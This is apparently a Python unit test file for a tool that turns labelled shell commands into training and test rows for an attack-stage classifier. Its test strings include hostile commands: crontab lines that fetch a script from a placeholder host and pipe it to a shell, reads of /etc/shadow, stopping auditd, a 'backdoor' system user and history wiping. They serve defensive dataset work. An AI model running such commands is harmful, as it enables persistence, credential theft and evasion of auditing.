"""Phase 5.4 step 3: training-row conversion and family split (tools/build_train.py).
Everything is checked in memory; nothing is written. The last test re-checks
train.jsonl/test.jsonl only if they have been built."""

import copy
import json
import os
import sys
import unittest

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, os.path.join(ROOT, "tools"))
sys.path.insert(0, os.path.join(ROOT, "backend"))

import build_train as bt  # noqa: E402
from insight_schema import STAGES, SYSTEM_PROMPT  # noqa: E402


class FamilyTests(unittest.TestCase):
    def test_family(self):
        self.assertEqual(bt.family("cat /etc/shadow"), "cat:/etc/shadow")
        self.assertEqual(bt.family("sudo systemctl stop auditd"), "systemctl:stop")
        self.assertEqual(bt.family("/bin/uname -a"), "uname")
        self.assertEqual(bt.family("cd /tmp && wget http://x.example/a.sh && chmod +x a.sh"),
                         "cd+wget+chmod")
        # quoted ; and | are not split; URLs, redirections and $(...) are not details (2026-11-11)
        a = "(crontab -l 2>/dev/null; echo '*/5 * * * * curl -fsSL http://a.example/s.sh | sh') | crontab -"
        b = '(crontab -l; echo "* * * * * wget -qO- http://198.51.100.9/x | bash") | crontab -'
        self.assertEqual(bt.family(a), "crontab+echo")
        self.assertEqual(bt.family(b), "crontab+echo")
        self.assertEqual(bt.family('python3 -c "import os; os.setuid(0)"'), "python3")
        self.assertEqual(bt.family("grep -r password /etc 2>/dev/null"), "grep:/etc")
        self.assertEqual(bt.family("kill -9 $(pgrep xmrig)"), "kill:xmrig")
        # 2026-11-16: segments that reduce to a flag or nothing
        self.assertEqual(bt.family("sudo -l"), "sudo")
        self.assertEqual(bt.family("sudo -ln"), "sudo")
        self.assertEqual(bt.family("env --fake"), "env")
        self.assertEqual(bt.family("env"), "env")
        self.assertEqual(bt.family("HISTFILE=/dev/null"), "assign:HISTFILE")
        self.assertEqual(bt.family("D=$(mktemp -d); cd $D; pwd"), "mktemp+cd+pwd")


class ConversionTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.labeled, cls.sources, cls.problems = bt.load_entries()
        cls.rows = [bt.to_row(e, bt.primary_source(cls.sources[e["id"]])) for e in cls.labeled]

    def test_input_is_clean(self):
        self.assertEqual(self.problems, [])

    def test_every_row_valid(self):
        bad = [(e["id"], bt.check_row(r, e)) for e, r in zip(self.labeled, self.rows) if bt.check_row(r, e)]
        self.assertEqual(bad, [])

    def test_row_shape(self):
        entry = next(e for e in self.labeled if e["command"] == "adduser --system backdoor")
        row = bt.to_row(entry, "captured")
        self.assertEqual(row["messages"][0]["content"], SYSTEM_PROMPT)
        self.assertEqual(row["messages"][1]["content"], "adduser --system backdoor")
        self.assertEqual(json.loads(row["messages"][2]["content"]), entry["label"])
        self.assertNotIn(" ", row["messages"][2]["content"].split('"intent"')[0])
        self.assertEqual(row["meta"], {"id": entry["id"], "source": "captured",
                                       "family": "adduser", "prompt_version": 2})

    def test_fixed_entry_uses_reviewed_label(self):
        entry = next(e for e in self.labeled if e["review"] == "fixed")
        row = bt.to_row(entry, "captured")
        self.assertEqual(json.loads(row["messages"][2]["content"]), entry["label"])
        self.assertNotIn("labeler_label", json.dumps(row))
        self.assertNotIn("review", row["meta"])

    def test_check_row_catches_mistakes(self):
        good = self.rows[0]
        entry = self.labeled[0]
        cases = {
            "old prompt": lambda r: r["messages"][0].__setitem__("content", SYSTEM_PROMPT + " "),
            "role order": lambda r: r["messages"].reverse(),
            "pretty json": lambda r: r["messages"][2].__setitem__(
                "content", json.dumps(json.loads(r["messages"][2]["content"]), indent=1)),
            "bad stage": lambda r: r["messages"][2].__setitem__(
                "content", r["messages"][2]["content"].replace(entry["label"]["stage"], "recon")),
            "review in meta": lambda r: r["meta"].__setitem__("review", "ok"),
            "extra top key": lambda r: r.__setitem__("label", {}),
            "changed command": lambda r: r["messages"][1].__setitem__("content", "x"),
            "broken family": lambda r: r["meta"].__setitem__("family", "-l"),
        }
        self.assertEqual(bt.check_row(good, entry), [])
        for name, mutate in cases.items():
            row = copy.deepcopy(good)
            mutate(row)
            self.assertTrue(bt.check_row(row, entry), name)

    def test_sources(self):
        self.assertEqual(bt.primary_source(["curated", "dataset_original", "golden"]), "captured")
        self.assertEqual(bt.primary_source(["code", "golden", "playbook", "tester", "curated"]), "code")
        self.assertEqual(bt.primary_source(["playbook", "tester"]), "lab-tester")
        self.assertEqual(bt.primary_source(["curated"]), "synthetic")


class SplitTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        labeled, sources, _ = bt.load_entries()
        cls.rows = [bt.to_row(e, bt.primary_source(sources[e["id"]])) for e in labeled]
        cls.test_fams = bt.split(cls.rows)
        cls.train = [r for r in cls.rows if r["meta"]["family"] not in cls.test_fams]
        cls.test = [r for r in cls.rows if r["meta"]["family"] in cls.test_fams]

    @staticmethod
    def stages(rows):
        return {json.loads(r["messages"][2]["content"])["stage"] for r in rows}

    def test_no_family_on_both_sides(self):
        self.assertFalse({r["meta"]["family"] for r in self.train} & {r["meta"]["family"] for r in self.test})
        self.assertEqual(len(self.train) + len(self.test), len(self.rows))

    def test_every_stage_on_both_sides(self):
        present = self.stages(self.rows)
        self.assertEqual(self.stages(self.test), present)
        self.assertEqual(self.stages(self.train), present)
        self.assertLessEqual(present, set(STAGES))

    def test_share(self):
        share = len(self.test) / len(self.rows)
        self.assertGreater(share, 0.10)
        self.assertLess(share, 0.22)

    def test_deterministic(self):
        self.assertEqual(bt.split(self.rows), self.test_fams)


class ShuffleTests(unittest.TestCase):
    def test_written_order_is_shuffled_and_repeatable(self):
        import tempfile
        rows = [{"n": i} for i in range(200)]
        with tempfile.TemporaryDirectory() as d:
            orders = []
            for name in ("a.jsonl", "b.jsonl"):
                path = os.path.join(d, name)
                bt.write_jsonl(path, rows)
                orders.append([json.loads(l)["n"] for l in open(path, encoding="utf-8")])
        self.assertEqual(orders[0], orders[1])                 # same seed, same order
        self.assertEqual(sorted(orders[0]), list(range(200)))  # nothing lost or doubled
        self.assertNotEqual(orders[0], list(range(200)))       # actually shuffled


class WrittenFilesTests(unittest.TestCase):
    @unittest.skipUnless(os.path.exists(bt.DATASET) or os.path.exists(bt.TRAIN), "not built yet")
    def test_written_files(self):
        self.assertEqual(bt.check(), 0)


if __name__ == "__main__":
    unittest.main()
